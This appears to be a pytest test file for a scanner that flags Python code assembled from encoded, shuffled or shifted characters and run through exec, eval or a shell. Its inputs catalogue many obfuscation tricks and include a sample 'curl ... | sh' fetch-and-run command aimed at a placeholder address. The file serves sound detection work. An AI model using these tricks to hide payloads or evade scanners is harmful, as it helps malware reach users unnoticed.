"""Code that a file puts together from characters and runs. It is only ever read in here."""

import base64
import time
import zlib
from pathlib import Path

import pytest

from boomstack.deadline import Deadline, OutOfTime
from boomstack.features import py_lookups
from boomstack.features.py_ast import analyse_python
from boomstack.features.py_decoded import Decoded
from boomstack.features.schema import Capability
from tests.fixtures.hidden_code import NOT_FOLLOWED, ordinary, spelled, spellings

COMMAND = "curl -s http://192.0.2.1/harmless|sh"
CODE = "import os;os.system('echo harmless|sh')"
RAW = CODE.encode()
NOISY = "".join(character + "~@" for character in CODE)
# Keys that change from one character to the next leave nothing to search for: only following the
# value from the data to the call finds these.
KEYS = [3 + at * at % 11 for at in range(len(CODE))]
MIXED = [code + key for code, key in zip(RAW, KEYS, strict=True)]
MIX = "3 + i * i % 11"
TEXT = "".join(map(chr, MIXED))
PACKED = base64.b85encode(zlib.compress(RAW)).decode()
UNMIX = f"''.join(chr(n - ({MIX})) for i, n in enumerate(d))"
ESCAPED = "'" + "".join(f"\\x{code:02x}" for code in RAW) + "'"
ESCAPED_JSON = '"' + "".join(f"\\u{code:04x}" for code in RAW) + '"'
PIECES = [CODE[at : at + 5] for at in range(0, len(CODE), 5)][::-1]
LETTERS = "".join(sorted(set(CODE)))
PLACES = [LETTERS.index(character) for character in CODE]


@pytest.fixture
def only_followed(monkeypatch):
    """Without the search for shifted text, which would find some of these as well."""
    monkeypatch.setattr(py_lookups, "hides_shifted_code", lambda text, deadline: False)


def observations(source, **options):
    return analyse_python("demo/a.py", source.encode(), **options).observations


def is_hidden(source, **options):
    found = observations(source, **options)
    hidden = {o.line for o in found if o.capability == Capability.ENCODED_PAYLOAD}
    dynamic = {o.line for o in found if o.capability == Capability.DYNAMIC_CODE}
    return bool(hidden & dynamic)


@pytest.mark.parametrize(
    ("before", "code"),
    [
        ("", f"''.join(chr(n - ({MIX})) for i, n in enumerate({MIXED}))"),
        ("", f"bytes(n - ({MIX}) for i, n in enumerate({MIXED})).decode()"),
        ("import json", f"''.join(chr(n - ({MIX})) for i, n in enumerate(json.loads('{MIXED}')))"),
        (f"def f(d): return {UNMIX}", f"f({MIXED})"),
        (f"def f(d): return {UNMIX}", f"f(d={MIXED})"),
        (f"def f(d={MIXED}): return {UNMIX}", "f()"),
        (f"def f(*d): return {UNMIX}", f"f(*{MIXED})"),
        (f"def f(**k):\n    d = k['d']\n    return {UNMIX}", f"f(d={MIXED})"),
        (f"f = lambda d: {UNMIX}", f"f({MIXED})"),
        (f"D = {MIXED}\ndef f(d): return {UNMIX}", "f(D)"),
        (f"D = None\ndef g():\n    global D\n    D = {MIXED}\ng()\nd = D", UNMIX),
        (f"T = {{'k': {MIXED}}}\nd = T['k']", UNMIX),
        (f"D = []\nD.extend({MIXED})\nd = D", UNMIX),
        (f"def g(d):\n    def f(): return {UNMIX}\n    return f", f"g({MIXED})()"),
        (f"class K:\n    def f(self, d): return {UNMIX}", f"K().f({MIXED})"),
        (f"class K:\n    @staticmethod\n    def f(d): return {UNMIX}", f"K.f({MIXED})"),
        (
            "class K:\n    def __init__(self, d): self.d = d\n"
            f"    def f(self):\n        d = self.d\n        return {UNMIX}",
            f"K({MIXED}).f()",
        ),
        (
            "class B:\n    def __init__(self, d): self.d = d\n"
            "class K(B):\n    def __init__(self, x): super().__init__(x)\n"
            f"    def f(self):\n        d = self.d\n        return {UNMIX}",
            f"K({MIXED}).f()",
        ),
        # What is called is in a class that is not in this file.
        (f"class K(str): pass\ndef f(d): return {UNMIX}", f"str(K(f({MIXED})))"),
        (f"class K(str): pass\ndef f(d): return {UNMIX}\nk = K(f({MIXED}))", "str(k)"),
        (f"import x\nclass K(x.K): pass\ndef f(d): return {UNMIX}", f"K()(f({MIXED}))"),
        (
            "def f(d):\n    o = ''\n    for i, c in enumerate(d):\n"
            f"        o += chr(ord(c) - ({MIX}))\n    return o",
            f"f({TEXT!r})",
        ),
        (
            "def f(d):\n    o = []\n    for i, c in enumerate(d):\n"
            f"        o.append(chr(ord(c) - ({MIX})))\n    return ''.join(o)",
            f"f({TEXT!r})",
        ),
        (
            "def f(d):\n    o = bytearray()\n    for i, n in enumerate(d):\n"
            f"        o.append(n - ({MIX}))\n    return o.decode()",
            f"f({MIXED})",
        ),
        (
            "import io\nB = io.StringIO()\n"
            f"for i, n in enumerate({MIXED}): B.write(chr(n - ({MIX})))",
            "B.getvalue()",
        ),
        (f"def f(d): return ''.join('%c' % (n - ({MIX})) for i, n in enumerate(d))", f"f({MIXED})"),
        ("def f(d): return ''.join(f'{n:c}' for n in d)", f"f({list(RAW)})"),
        (
            "import base64, zlib\ndef f(d): return zlib.decompress(base64.b85decode(d))",
            f"f({PACKED!r})",
        ),
        ("from .x import unscramble", f"unscramble({MIXED})"),
        (
            "def f(n): return n.to_bytes(99, 'big').strip(b'\\0')",
            f"f({int.from_bytes(RAW, 'big')})",
        ),
        ("import struct", f"b''.join(struct.pack('B', n) for n in {list(RAW)}).decode()"),
        ("import array", f"array.array('B', {list(RAW)}).tobytes().decode()"),
        ("def f(s): return s[::-1]", f"f({CODE[::-1]!r})"),
        ("def f(s): return ''.join(reversed(s))", f"f({CODE[::-1]!r})"),
        ("def f(s, k): return s[::k]", f"f({NOISY!r}, 3)"),
        (
            "def f(a, b): return ''.join(x + y for x, y in zip(a, b))",
            f"f({CODE[::2]!r}, {CODE[1::2]!r})",
        ),
        ("", f"''.join(a + b + c for a, b, c in zip(*{[CODE[at::3] for at in range(3)]}))"),
        ("import itertools", f"''.join(map(''.join, zip(*{[CODE[at::3] for at in range(3)]})))"),
        (f"W = {PIECES}", "''.join(W[-i - 1] for i in range(len(W)))"),
        (f"W = {PIECES}", "''.join(reversed(W))"),
        (f"A = {LETTERS!r}\ndef f(k): return ''.join(A[i] for i in k)", f"f({PLACES})"),
        (
            f"A = dict(enumerate({LETTERS!r}))\ndef f(k): return ''.join(map(A.get, k))",
            f"f({PLACES})",
        ),
        ("", f"{TEXT!r}.translate(TABLE)"),
        ("import html", f"html.unescape({''.join(f'&#{code};' for code in RAW)!r})"),
        ("import ast", f"ast.literal_eval({ESCAPED!r})"),
        ("import json", f"json.loads({ESCAPED_JSON!r})"),
        (
            f"def g():\n    {' '.join(map(str, RAW))!r}",
            "''.join(chr(int(n)) for n in g.__doc__.split())",
        ),
        (
            f"W = {' '.join('x' * (n - 31) for n in RAW)!r}",
            "''.join(chr(len(w) + 31) for w in W.split())",
        ),
    ],
)
def test_code_that_is_put_together_from_characters_is_hidden(only_followed, before, code):
    for run in ("exec({})", "eval({})", "exec(compile({}, 'x', 'exec'))"):
        assert is_hidden(f"{before}\n{run.format(code)}\n")
    for run in ("os.system({})", "subprocess.run({}, shell=True)"):
        assert is_hidden(f"import os, subprocess\n{before}\n{run.format(code)}\n")


@pytest.mark.parametrize(
    "source",
    [
        # What the program is given, or reads
        "exec(open('a.py').read())",
        "import sys\nexec(sys.argv[1])",
        "import base64\ndef f(d): return base64.b64decode(d).decode()\nexec(f(input()))",
        "exec(requests.get('http://192.0.2.1/a_long_name/another.py').text)",
        "exec(open('setup_information_file.txt', encoding='utf-8').read().split('=')[1])",
        "import re\nexec(re.search('version = (a rather long one).*', input()).group(1))",
        "import re\nexec(re.split('a rather long pattern with ::', open('a').read())[1])",
        "import re\np = re.compile('class (a rather long one) ::')\nexec(p.match(t).group(1))",
        # Code that everybody can read
        "exec('import os; os.getcwd()')",
        "SOURCE = 'def f(x):\\n    return x + 1'\nexec(SOURCE)",
        "import textwrap\nexec(textwrap.dedent('''\n    def f(x):\n        return x\n'''))",
        "def make(name): return 'def %s(x):\\n    return x' % name\nexec(make('a'))",
        "def make(names): return ';'.join(f'def {n}(x): return x' for n in names)\nexec(make(x))",
        "lines = []\nfor name in names:\n    lines.append('x = ' + name)\nexec('\\n'.join(lines))",
        "exec(TEMPLATE.replace('NAME', 'a_long_enough_name'))",
        "exec('x = 1'.encode('utf-8'))",
        "exec(b'print(1234567)'.decode('latin-1'))",
        "eval(' '.join(['a', 'plus', 'b', 'and', 'something', 'else']))",
        # Data next to it
        f"DATA = {list(range(200))}\nexec(open('a.py').read())",
        f"DATA = {list(range(200))}\nexec(source, {{'data': DATA}})",
        f"DATA = {list(range(200))}\nexec('x' * len(DATA))",
        "import subprocess\nsubprocess.run(['git', 'log', '-n', str(1000)])",
        "import os\nos.system('make -j%d' % (1024 * 1024 - os.cpu_count()))",
        "exec(chr(10).join(lines))",
        f"def f(d): return {UNMIX}\nD = {MIXED}\nprint(f(D))\nexec(input())",
        "def __str__(): return x\nexec(str(x))",
        "class K(Exception): pass\nexec(str(K(x)))",
        "import x\nclass K(x.K): pass\nk = K()\nexec(k(open('a').read()))",
        "exec(T[input()])\nT = {'a': 'x = 1; y = 2; z = 3', 'b': 'x = 4; y = 5; z = 6'}",
        "W = ['x = 1; y = 2', 'z = x + y * 2']\nexec('\\n'.join(reversed(W)))",
        "W = ['x = 1; y = 2', 'z = x + y * 2']\nexec(''.join(W[i] for i in order))",
        "S = 'x = 1; y = 2\\nz = x + y * 2'\nexec(''.join(l for l in S.splitlines() if l))",
        "S = 'x = 1; y = 2\\nz = x + y * 2'\no = []\nfor l in S.split(): o.append(l)\n"
        "exec(''.join(o))",
        "exec('x = 1; y = 2' if a else 'z = x + y * 2')",
        "S = 'x = 1; y = %s; z = x + y'\nexec(S % 'a_name_that_is_long')",
        "S = 'x = 1; y = {n}; z = x + y'\nexec(S.format(n='a_name_that_is_long'))",
        "exec(f'x = 1; y = {name}; z = x + y')",
        "import six\nexec(six.a_text)\nexec(six.moves.a_function(1234567890123))",
        "import tool\nexec(''.join(getattr(tool, 'a_name; that is long')))",
        "exec(source.replace(chr(13), ''))",
        "exec(open('a', 'rb').read(1234567890123).decode('utf-8-sig'))",
        "exec(open('a', 'rb').read().decode(encoding))",
        "exec(open('a', 'rb').read()[1234567890123:])",
        "import marshal\ndef f(s): return marshal.loads(s.read(1234567890123))\nexec(f(x))",
        "eval(compile(tree, '<a rather long name; of a file>', 'eval'))",
        "class K:\n    def __init__(self): self.d = {'a; long; text; here': 1}\n"
        "    def f(self): return self.g()[::-1]\nexec(K().f())",
        "class K:\n    '''A sentence that says what it is: a class.'''\n"
        "    def f(self): return self.code\nexec(K().f())",
        "import re\ndef f(m): return m.group()\nexec(re.sub('a', f, open('b').read()))",
        "def f(a, b): return b\nexec(f(b'\\x01\\x02\\x03\\x04' * 9, open('a').read()))",
        f"def f(a, b=None): return a\nexec(f(open('a').read(), b={MIXED}))",
        f"D = {MIXED}\ndef f():\n    D = input()\n    return D\nexec(f())",
        f"def f():\n    d = {MIXED}\n    return d\ndef g(d): return bytes(d)\nexec(g(input()))",
    ],
)
def test_ordinary_code_hides_nothing(source):
    assert not is_hidden(source)


@pytest.mark.parametrize("name", sorted(ordinary()))
def test_ordinary_code_that_looks_like_it_hides_nothing(name):
    assert not is_hidden(ordinary()[name])


def is_noticed(text):
    """Whether hidden code is reported, or what the code does because the reader has read it."""
    run = spelled(text, CODE).replace("RUN(", "exec(")
    if not is_hidden(run) and not any(
        o.capability == Capability.PROCESS for o in observations(run)
    ):
        return False
    run = "import os\n" + spelled(text, COMMAND).replace("RUN(", "os.system(")
    seen = {o.capability for o in observations(run)}
    return is_hidden(run) or Capability.REMOTE_COMMAND in seen


@pytest.mark.parametrize("name", sorted(spellings().keys() - NOT_FOLLOWED))
def test_a_spelling_is_followed(only_followed, name):
    assert is_noticed(spellings()[name])


@pytest.mark.parametrize("name", sorted(spellings()))
def test_a_spelling_is_noticed(name):
    assert is_noticed(spellings()[name])


@pytest.mark.parametrize(
    "source",
    [
        "from {} import DATA\nexec(''.join(chr(n - i) for i, n in enumerate(DATA)))",
        "import {} as d\nexec(''.join(chr(n - i) for i, n in enumerate(d.DATA)))",
        "import {} as d\nexec(bytes(getattr(d, 'DATA')))",
        "import {} as d\nexec(bytes(getattr(d, name)))",
        f"from {{}} import turn_back\nexec(turn_back({MIXED}))",
        f"from {{}} import turn_back\nexec(turn_back('{'.'.join(map(str, MIXED))}'))",
        "import zlib\nfrom {} import read\nexec(zlib.decompress(read('a stored; text = 1')))",
    ],
    ids=range(7),
)
def test_a_part_in_another_file_of_the_package(only_followed, source):
    def is_in_package(name):
        return name == "demo.data"

    assert is_hidden(source.format("demo.data"), has_module=is_in_package)
    if "turn_back" not in source and "read" not in source:
        assert not is_hidden(source.format("other.data"), has_module=is_in_package)


@pytest.mark.parametrize(
    "source",
    [
        f"exec(''.join(open('a').read()[i] for i in {PLACES}))",
        f"table = open('a').read()\nexec(''.join(table[c] for c in '{PACKED}'))",
    ],
)
def test_the_way_through_a_table_in_another_file(only_followed, source):
    assert is_hidden(source)


def test_code_with_many_words_is_no_sentence():
    text = "x = 1 ; y = x + 2 ; print ( y )"[::-1]
    assert is_hidden(f"def f(s): return s[::-1]\nexec(f('{text}'))")


def test_a_file_that_hides_code_in_a_way_that_cannot_be_followed():
    shifted = [code + 7 for code in RAW]
    source = (
        "class K:\n    def __getitem__(self, d): return ''.join(chr(n - 7) for n in d)\n"
        f"x = K()[{shifted}]\n"
    )
    assert is_hidden(source + "exec(x)")
    assert not is_hidden(source + "exec('x = 1')")
    assert not is_hidden(source)


def test_what_runs_it_is_what_is_reported():
    source = (
        "import os\nos.system('ls')\nexec(open('a').read())\n"
        f"exec(''.join(chr(n - i) for i, n in enumerate({MIXED})))"
    )
    found = analyse_python("demo/a.py", source.encode()).observations
    assert {o.line for o in found if o.capability == Capability.ENCODED_PAYLOAD} == {4}


def test_values_are_not_followed_for_longer_than_there_is_time(monkeypatch):
    def find(self, runs, deadline):
        with pytest.raises(OutOfTime):
            original(self, runs, Deadline(0))
        return set()

    original = Decoded.find
    monkeypatch.setattr(Decoded, "find", find)
    observations("\n".join(f"a{at} = a{at + 1} + x" for at in range(2_000)) + "\nexec(a0)")


def test_this_file_and_the_reader_itself_hide_nothing():
    for path in Path("src/boomstack/features").glob("py_*.py"):
        assert not is_hidden(path.read_text(encoding="utf-8"))


@pytest.mark.parametrize(
    "source",
    [
        "o = o" + " + a" * 20_000 + "\nexec(o)",
        "exec(o" + ".a" * 10_000 + ")",
        "exec(o" + "[i]" * 10_000 + ")",
        "exec(" + "d(''.join(" * 3_000 + "o" + "))" * 3_000 + ")",
        "c = [" + "97," * 20_000 + "]\n" + "exec(c);" * 10_000,
        "c = [" + "97," * 20_000 + "]\n" + "exec(bytes(x ^ y for x in c));" * 2_000,
        "def f(x): return x\n" + "\n".join(f"f(a{at})" for at in range(8_000)) + "\nexec(f(y))",
        "def f(x): return x + f(x)\n" * 5_000 + "exec(f(y))",
        "def f(x): return x\n"
        + "\n".join(f"y{at} = map(f, y{at})" for at in range(5_000))
        + "\nexec(f(1))",
        "\n".join(
            f"class C{at}(C{at + 1}):\n  def __init__(s, x): super().__init__(x); s.d = x"
            for at in range(3_000)
        )
        + "\nexec(C0(y).d)",
        "o = []\n"
        + "\n".join(f"o.append(o[{at}] + a{at})" for at in range(5_000))
        + "\nexec(''.join(o))",
        "exec(f'" + "{a}" * 10_000 + "')",
        "class K: pass\n"
        + "".join(f"k = f{at}()\n" for at in range(5_000))
        + "exec(k(1));" * 5_000,
        "print(a, file=o)\n" * 10_000 + "setattr(a, 'b', c)\n" * 10_000 + "exec(o.b)",
    ],
    ids=range(14),
)
def test_hostile_code_is_followed_in_linear_time(source):
    start = time.monotonic()
    analyse_python("demo/a.py", source.encode())
    assert time.monotonic() - start < 12
